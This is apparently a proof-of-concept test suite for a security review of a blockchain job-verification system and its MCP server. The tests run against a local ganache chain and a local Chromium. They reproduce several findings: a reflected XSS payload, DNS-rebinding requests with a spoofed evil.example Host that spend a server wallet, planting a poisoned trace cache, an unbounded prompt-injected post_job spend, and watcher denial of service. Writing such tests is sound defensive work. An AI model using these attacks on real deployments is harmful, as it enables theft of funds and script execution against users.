// Proof-of-concept tests for the off-chain security review (docs: the review report). Each test
// reproduces one finding against the code as it is, so it PASSES while the bug is there. A fix
// should flip the test's key assertion; update the test then.
//
// Local only: ganache in-process (over HTTP where a child process needs it), Playwright with
// Chromium for the browser findings (skipped when either is missing). No real network is used.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, mkdtempSync, mkdirSync, writeFileSync, readdirSync, cpSync, existsSync } from 'node:fs';
import { request as httpRequest } from 'node:http';
import { spawn, execFileSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import ganache from 'ganache';
import { JsonRpcProvider, Wallet, ContractFactory, Contract, parseEther, toQuantity, ZeroHash } from 'ethers';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js';
import { load, pack, hexToBytes, bytesToHex } from '../src/tap02.js';
import { Operator, Challenger } from '../src/agents.js';
import { artifact, readJob } from '../src/chain.js';
import { streamedTrace } from '../src/stream-trace.js';
import { createServer } from '../src/mcp.js';
import { WalletBridge } from '../src/wallet.js';

const vectors = JSON.parse(readFileSync(new URL('../vendor-tap02/vectors.json', import.meta.url)));
const byName = Object.fromEntries(vectors.valid.map((v) => [v.name, v]));
const BOND = parseEther('1');
const WINDOW = 600;
const ZERO = '0x0000000000000000000000000000000000000000';

let server, url, provider, keys, poster, liar, cpu, oc;
const circuits = {}; // name -> { id, c, addr }

const deploy = async (name, signer, ...args) => {
  const a = artifact(name);
  const ct = await new ContractFactory(a.abi, a.bytecode, signer).deploy(...args);
  await ct.waitForDeployment();
  return ct;
};
async function register(name) {
  const v = byName[name];
  const c = load(hexToBytes(v.netlist), v.nIn, v.nOut);
  const id = Number(await cpu.nextId());
  await (await cpu.store(v.netlist, v.nIn, v.nOut, c.nState, c.nGates)).wait();
  circuits[name] = { id, c, addr: (await cpu.getAddress()).toLowerCase() };
}
async function post(name, beats = 1, fee = 0n, from = poster) {
  const { id, c, addr } = circuits[name];
  const rc = await (await oc.connect(from).postJob(addr, id, bytesToHex(pack(new Array(c.nIn).fill(1))), bytesToHex(pack(new Array(c.nState).fill(0))), beats, false, { value: fee })).wait();
  return Number(rc.logs.map((l) => { try { return oc.interface.parseLog(l); } catch { return null; } }).find((e) => e?.name === 'JobPosted').args.jobId);
}
const mine = async (seconds) => { await provider.send('evm_increaseTime', [seconds]); await provider.send('evm_mine', []); };
const challengedJobs = async () => (await oc.queryFilter(oc.filters.Challenged())).map((e) => Number(e.args.jobId));
const fresh = async (eth = '10') => {
  const w = Wallet.createRandom(provider);
  if (eth !== '0') await (await poster.sendTransaction({ to: w.address, value: parseEther(eth) })).wait();
  return w;
};
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

before(async () => {
  const port = 20000 + Math.floor(Math.random() * 20000);
  server = ganache.server({ logging: { quiet: true }, chain: { hardfork: 'shanghai' }, wallet: { deterministic: true, totalAccounts: 6, defaultBalance: 100000 } });
  await server.listen(port);
  url = `http://127.0.0.1:${port}`;
  keys = Object.values(server.provider.getInitialAccounts()).map((a) => a.secretKey);
  provider = new JsonRpcProvider(url, undefined, { cacheTimeout: -1, batchMaxCount: 1 });
  poster = new Wallet(keys[0], provider);
  liar = new Wallet(keys[1], provider);
  cpu = await deploy('MockProcessor', poster);
  oc = await deploy('Overclock', poster, BOND, WINDOW, ZERO, poster.address, 0, 0, 0, ZERO);
  await register('popcount8_3151');
  await register('toggle');
});
after(async () => { await server?.close(); });

// ------------------------------------------------------------------------------------------------
// Watcher: a challenge that fails once is never tried again.

test('review H-1: a watcher whose challenge fails once (empty wallet, RPC hiccup) never re-checks that claim, so the lie finalizes', async () => {
  const jobId = await post('popcount8_3151');
  const op = new Operator({ oc, signer: liar, name: 'liar', lie: () => 3 });
  op.only = new Set([jobId]);
  await op.tick(); // claims a wrong trace
  // the watcher's wallet is empty for a moment (or the RPC drops the request): the challenge fails
  const watcherWallet = await fresh('0');
  const watcher = new Challenger({ oc, signer: watcherWallet, name: 'watcher' });
  watcher.only = new Set([jobId]);
  await assert.rejects(watcher.tick(), /insufficient funds|funds/i);
  // topped up again, it keeps polling well inside the window, but never challenges
  await (await poster.sendTransaction({ to: watcherWallet.address, value: parseEther('10') })).wait();
  for (let i = 0; i < 3; i++) await watcher.tick();
  assert.ok(!(await challengedJobs()).includes(jobId), 'the watcher never challenged the wrong claim');
  await mine(WINDOW + 1);
  await (await oc.connect(liar).finalize(jobId)).wait();
  assert.equal((await readJob(oc, jobId)).finalized, true, 'the lie finalized while a watcher was running');
});

// ------------------------------------------------------------------------------------------------
// Watcher: one huge job, claimed first, keeps it busy forever. Nothing in postJob caps beats.

test('review H-2: a 4-billion-beat job claimed with junk keeps the watcher busy, so a later lie on another job finalizes', { timeout: 120000 }, async () => {
  const attacker = await fresh('10');
  const big = await post('toggle', 2 ** 32 - 1, 0n, attacker); // accepted: no cap on beats * leaves
  const { c } = circuits.toggle;
  await (await oc.connect(attacker).claim(big, ZeroHash, bytesToHex(pack(new Array(c.nOut).fill(0))), bytesToHex(pack(new Array(c.nState).fill(0))), { value: BOND })).wait();
  const victim = await post('popcount8_3151');
  const op = new Operator({ oc, signer: liar, name: 'liar', lie: () => 5 });
  op.only = new Set([victim]);
  await op.tick();

  // `overclock watch` as shipped (bin/overclock.js: default stream options), restricted to these two jobs
  const watcherKey = keys[2];
  const dir = mkdtempSync(join(tmpdir(), 'review-h2-'));
  const src = `
    import { JsonRpcProvider, Wallet, Contract } from ${JSON.stringify(import.meta.resolve('ethers'))};
    import { Challenger } from ${JSON.stringify(new URL('../src/agents.js', import.meta.url).href)};
    import { artifact } from ${JSON.stringify(new URL('../src/chain.js', import.meta.url).href)};
    const p = new JsonRpcProvider(${JSON.stringify(url)}, undefined, { cacheTimeout: -1 });
    const s = new Wallet(${JSON.stringify(watcherKey)}, p);
    const w = new Challenger({ oc: new Contract(${JSON.stringify(await oc.getAddress())}, artifact('Overclock').abi, s), signer: s, name: 'watcher', stream: { above: 2 ** 27, workers: 1, dir: ${JSON.stringify(dir)} }, log: (e) => console.log(e.what) });
    w.only = new Set([${big}, ${victim}]);
    for (;;) { try { await w.tick(); } catch (e) { console.error(e.message); } await new Promise((r) => setTimeout(r, 500)); }
  `;
  const file = join(dir, 'watch.mjs');
  writeFileSync(file, src);
  const child = spawn(process.execPath, [file], { cwd: new URL('..', import.meta.url).pathname, stdio: ['ignore', 'pipe', 'pipe'] });
  let out = '';
  child.stdout.on('data', (d) => { out += d; });
  child.stderr.on('data', (d) => { out += d; });
  try {
    await sleep(15000); // a watcher polls every few seconds; it gets 15 s, the window is 600 s here and 120 s on testnet
    assert.ok(!(await challengedJobs()).includes(victim), `the watcher never reached the lie (watcher said: ${out.trim() || 'nothing'})`);
    assert.ok(!(await challengedJobs()).includes(big), 'nor did it challenge the junk claim');
    assert.equal(child.exitCode, null, `the watcher is still running: busy tracing the huge job, not crashed (exit ${child.exitCode} ${child.signalCode}: ${out.slice(-600)})`);
    assert.doesNotMatch(out, /re-ran job/, 'it never finished re-running anything');
  } finally {
    child.kill('SIGKILL');
  }
  await mine(WINDOW + 1);
  await (await oc.connect(liar).finalize(victim)).wait();
  assert.equal((await readJob(oc, victim)).finalized, true, 'the lie finalized');
  await (await oc.connect(attacker).finalize(big)).wait(); // and the junk claim too: the attacker loses nothing
  assert.equal((await readJob(oc, big)).finalized, true);
});

// ------------------------------------------------------------------------------------------------
// Watcher and operator: the streamed-trace cache lives in a shared, predictable directory and is trusted.

test('review M-1: another local user who plants a cached trace under the shared tmp dir makes the watcher accept a lie', { timeout: 120000 }, async () => {
  const shared = mkdtempSync(join(tmpdir(), 'review-m1-tmp-'));
  const saved = process.env.TMPDIR;
  process.env.TMPDIR = shared; // what os.tmpdir() returns: /tmp for everyone on a normal host
  try {
    const jobId = await post('toggle', 100000); // over 2^16 leaves, so the root comes from the cached chunk roots
    const job = await readJob(oc, jobId);
    const { c } = circuits.toggle;
    const FAULT = 7;
    // the liar claims a wrong trace (streamed, in its own private dir)
    const liarDir = mkdtempSync(join(tmpdir(), 'liar-'));
    const op = new Operator({ oc, signer: liar, name: 'liar', lie: () => FAULT, stream: { above: 0, workers: 1, dir: liarDir } });
    op.only = new Set([jobId]);
    await op.tick();
    // the attacker (any local account) computes both traces from public data and plants the lie under the honest key
    const scratch = mkdtempSync(join(tmpdir(), 'attacker-'));
    await streamedTrace(c, job, { workers: 1, dir: join(scratch, 'honest') });
    await streamedTrace(c, job, { workers: 1, dir: join(scratch, 'lie'), fault: FAULT });
    const one = (d) => join(d, readdirSync(d)[0]);
    const honestKey = JSON.parse(readFileSync(join(one(join(scratch, 'honest')), 'meta.json'), 'utf8')).key;
    const plant = join(shared, 'overclock-stream', honestKey.slice(0, 16));
    mkdirSync(plant, { recursive: true });
    cpSync(one(join(scratch, 'lie')), plant, { recursive: true });
    const meta = JSON.parse(readFileSync(join(plant, 'meta.json'), 'utf8'));
    writeFileSync(join(plant, 'meta.json'), JSON.stringify({ ...meta, key: honestKey }));
    // a watcher with the default cache dir (join(os.tmpdir(), 'overclock-stream')) re-runs the claim
    const said = [];
    const watcher = new Challenger({ oc, signer: new Wallet(keys[3], provider), name: 'watcher', stream: { above: 0, workers: 1 }, log: (e) => said.push(e.what) });
    watcher.only = new Set([jobId]);
    await watcher.tick();
    assert.ok(said.some((s) => /claim is correct/.test(s)), `the watcher calls the lie correct: ${said.join(' | ')}`);
    assert.ok(!(await challengedJobs()).includes(jobId));
    await mine(WINDOW + 1);
    await (await oc.connect(liar).finalize(jobId)).wait();
    assert.equal((await readJob(oc, jobId)).finalized, true);
  } finally {
    if (saved === undefined) delete process.env.TMPDIR; else process.env.TMPDIR = saved;
  }
});

// ------------------------------------------------------------------------------------------------
// "missing revert data": the watcher reads its brand-new game from a node one block behind.

class LaggingProvider extends JsonRpcProvider {
  async send(method, params) {
    if (this.lag && method === 'eth_call' && params[1] === 'latest') {
      const n = BigInt(await super.send('eth_blockNumber', []));
      params = [params[0], toQuantity(n - 1n)];
    }
    return super.send(method, params);
  }
}

test('review L-1 (the testnet "missing revert data"): right after challenging, the watcher reads games(id) from a node that has not seen the block, and that tick throws', async () => {
  const jobId = await post('popcount8_3151');
  const op = new Operator({ oc, signer: liar, name: 'liar', lie: () => 2 });
  op.only = new Set([jobId]);
  await op.tick();
  const lagging = new LaggingProvider(url, undefined, { cacheTimeout: -1, batchMaxCount: 1 });
  const s = new Wallet(keys[4], lagging);
  const watcher = new Challenger({ oc: new Contract(await oc.getAddress(), artifact('Overclock').abi, s), signer: s, name: 'watcher' });
  watcher.only = new Set([jobId]);
  // bin/overclock.js passes no `settle`, so nothing waits for the read side to catch up after a send
  lagging.lag = false;
  await watcher.tick(); // re-runs the claim and challenges it
  // X Layer's load-balanced RPC may answer the next reads from a node one block behind
  lagging.lag = true;
  const gameId = [...watcher.games.keys()].at(-1);
  // games is an array, so reading an index the lagging node does not have yet reverts (Panic 0x32;
  // X Layer's RPC strips the data, which ethers reports as "missing revert data")
  await assert.rejects(watcher.oc.games(gameId), /revert|out-of-bounds|0x32/i);
  await assert.rejects(watcher.tick(), /revert|out-of-bounds|0x32/i, 'the tick throws at the game read');
  lagging.lag = false;
  await watcher.tick(); // harmless: the next tick sees the game and goes on
  assert.ok(watcher.games.has(gameId));
});

// ------------------------------------------------------------------------------------------------
// MCP server

async function mcpClient(ctx) {
  const [a, b] = InMemoryTransport.createLinkedPair();
  await createServer(ctx).connect(a);
  const c = new Client({ name: 'review', version: '1.0.0' });
  await c.connect(b);
  return c;
}
const callTool = async (c, name, args = {}) => {
  const r = await c.callTool({ name, arguments: args }, undefined, { timeout: 120000 });
  const text = r.content[0].text;
  if (r.isError) throw new Error(`${name}: ${text}`);
  return JSON.parse(text);
};

test('review M-2: with OVERCLOCK_PRIVATE_KEY any tool call signs with no spending limit (a prompt-injected post_job pays 5,000 OKB)', async () => {
  const key = await fresh('6000');
  const c = await mcpClient({ provider, overclock: await oc.getAddress(), signer: key });
  const before = await provider.getBalance(key.address);
  const r = await callTool(c, 'post_job', { processor: circuits.popcount8_3151.addr, circuitId: circuits.popcount8_3151.id, inputs: '0xff', fee: '5000' });
  assert.equal(typeof r.jobId, 'number');
  assert.ok(before - (await provider.getBalance(key.address)) >= parseEther('5000'), 'the fee left the wallet with no confirmation and no cap');
  await c.close();
});

// Raw HTTP with a chosen Host header: what a DNS-rebinding page (evil.example resolving to 127.0.0.1) sends.
function rawPost(port, path, body, headers = {}) {
  return new Promise((ok, bad) => {
    const data = JSON.stringify(body);
    const req = httpRequest({ host: '127.0.0.1', port, path, method: 'POST', headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'content-length': Buffer.byteLength(data), ...headers } }, (res) => {
      let t = '';
      res.on('data', (d) => { t += d; });
      res.on('end', () => ok({ status: res.statusCode, headers: res.headers, body: t }));
    });
    req.on('error', bad);
    req.end(data);
  });
}
function startMcp(args, env) {
  const port = 20000 + Math.floor(Math.random() * 20000);
  const child = spawn(process.execPath, [new URL('../bin/overclock-mcp.js', import.meta.url).pathname, '--http', '--port', String(port), ...args], { env: { ...process.env, RPC_URL: url, OVERCLOCK: '', ...env }, stdio: ['ignore', 'ignore', 'pipe'] });
  let err = '';
  child.stderr.on('data', (d) => { err += d; });
  const ready = (async () => { for (let i = 0; i < 100 && !/overclock-mcp: http/.test(err); i++) await sleep(100); })();
  return { port, child, ready, log: () => err };
}

test('review H-3: the HTTP MCP server checks neither Host nor caller; with OVERCLOCK_PRIVATE_KEY a request from a rebinding web page spends the key', { timeout: 60000 }, async () => {
  const key = await fresh('200');
  const s = startMcp([], { OVERCLOCK: await oc.getAddress(), OVERCLOCK_PRIVATE_KEY: key.privateKey });
  try {
    await s.ready;
    const host = { host: `rebind.evil.example:${s.port}`, origin: `http://rebind.evil.example:${s.port}` };
    const init = await rawPost(s.port, '/mcp', { jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 'evil', version: '1' } } }, host);
    assert.equal(init.status, 200, `initialize from a foreign Host is accepted: ${init.body}`);
    const sid = init.headers['mcp-session-id'];
    await rawPost(s.port, '/mcp', { jsonrpc: '2.0', method: 'notifications/initialized' }, { ...host, 'mcp-session-id': sid });
    const before = await provider.getBalance(key.address);
    const r = await rawPost(s.port, '/mcp', { jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'post_job', arguments: { processor: circuits.popcount8_3151.addr, circuitId: circuits.popcount8_3151.id, inputs: '0xff', fee: '150' } } }, { ...host, 'mcp-session-id': sid });
    assert.match(r.body, /"jobId/, `post_job ran for the foreign caller: ${r.body}`);
    assert.ok(before - (await provider.getBalance(key.address)) >= parseEther('150'), 'the server wallet paid 150 for a stranger');
  } finally {
    s.child.kill('SIGKILL');
  }
});

test('review L-2: --read-only still starts the operator when OVERCLOCK_OPERATOR_KEY is set, and it sends transactions', { timeout: 60000 }, async () => {
  const jobId = await post('popcount8_3151');
  const key = await fresh('10');
  const s = startMcp(['--read-only'], { OVERCLOCK: await oc.getAddress(), OVERCLOCK_OPERATOR_KEY: key.privateKey, OPERATOR_POLL_MS: '300' });
  try {
    await s.ready;
    let j;
    for (let i = 0; i < 100; i++) { j = await readJob(oc, jobId); if (j.claimant !== ZERO) break; await sleep(200); }
    assert.equal(j.claimant.toLowerCase(), key.address.toLowerCase(), `a --read-only server claimed job ${jobId}`);
    assert.match(s.log(), /read-only/);
  } finally {
    s.child.kill('SIGKILL');
  }
});

// ------------------------------------------------------------------------------------------------
// Browser findings

async function launch() {
  const mod = process.env.PLAYWRIGHT_MODULE || (existsSync(`${process.env.HOME}/.dev-browser/node_modules/playwright/index.mjs`) ? `${process.env.HOME}/.dev-browser/node_modules/playwright/index.mjs` : 'playwright');
  const { chromium } = await import(mod);
  const exe = [process.env.CHROMIUM, '/usr/bin/chromium', '/usr/bin/chromium-browser', '/usr/bin/google-chrome'].find((f) => f && existsSync(f));
  return chromium.launch(exe ? { executablePath: exe } : {});
}
let browser = null;
try { browser = await launch(); } catch { /* no browser here */ }
const e2e = { skip: browser ? false : 'no Playwright and Chromium here', timeout: 90000 };
after(async () => { await browser?.close(); });

test('review H-4: the site has a reflected XSS: ?contract= lands unescaped in the job board\'s innerHTML when the RPC fails', e2e, async () => {
  const out = join(mkdtempSync(join(tmpdir(), 'review-web-')), 'page.html');
  execFileSync(process.execPath, ['scripts/build-web.js', 'web/demo-run.json', out], { cwd: new URL('..', import.meta.url) });
  const page = await browser.newPage();
  // no network at all: every X Layer node "fails", which is also what an invalid contract address gets back
  await page.route((u) => !/^(file|data|about):/.test(u.protocol), (r) => r.abort());
  const payload = 'x"><img src=x onerror="document.body.dataset.pwned=1">';
  await page.goto(`file://${out}?contract=${encodeURIComponent(payload)}#board`);
  await page.waitForFunction(() => document.body.dataset.pwned === '1', null, { timeout: 30000 });
  assert.equal(await page.evaluate(() => document.body.dataset.pwned), '1', 'attacker script ran on the site origin');
  await page.close();
});

test('review M-3: two open approval pages (a reload, phone and laptop) each send the same request, so one post_job pays twice', e2e, async () => {
  const from = new Wallet(keys[5], provider);
  const bridge = new WalletBridge({ provider, chainId: Number((await provider.getNetwork()).chainId), rpcUrl: url });
  const link = await bridge.listen(0);
  const sends = [];
  const openPage = async (delayMs) => {
    const page = await browser.newPage();
    await page.exposeFunction('nodeSend', async (tx) => {
      sends.push(tx);
      return provider.send('eth_sendTransaction', [{ ...tx, from: from.address }]); // ganache: this account is unlocked
    });
    await page.addInitScript(({ addr, chainId, delayMs }) => {
      window.ethereum = {
        request: async ({ method, params }) => {
          if (method === 'eth_requestAccounts' || method === 'eth_accounts') return [addr];
          if (method === 'eth_chainId') return chainId;
          if (method === 'eth_sendTransaction') { await new Promise((r) => setTimeout(r, delayMs)); return window.nodeSend(params[0]); } // the user reads, then approves
          return null;
        },
        on() {},
      };
    }, { addr: from.address, chainId: toQuantity((await provider.getNetwork()).chainId), delayMs });
    await page.goto(link);
    return page;
  };
  const p1 = await openPage(3000);
  await sleep(1500); // page 1 connects
  const req = bridge.signer.sendTransaction({ to: await oc.getAddress(), data: oc.interface.encodeFunctionData('postJob', [circuits.popcount8_3151.addr, circuits.popcount8_3151.id, '0xff', '0x', 1, false]), value: parseEther('7') });
  await sleep(1500); // page 1 has handed it to the wallet and the prompt is open
  const p2 = await openPage(500); // the user opens the link again (or reloads)
  const sent = await req;
  for (let i = 0; i < 50 && sends.length < 2; i++) await sleep(200);
  await sleep(1500);
  assert.equal(sends.length, 2, 'both pages sent the one request');
  const posted = (await oc.queryFilter(oc.filters.JobPosted(), sent.blockNumber - 2)).length;
  assert.ok(posted >= 2, 'two jobs posted, two fees paid, for one tool call');
  await p1.close(); await p2.close();
  bridge.close();
});
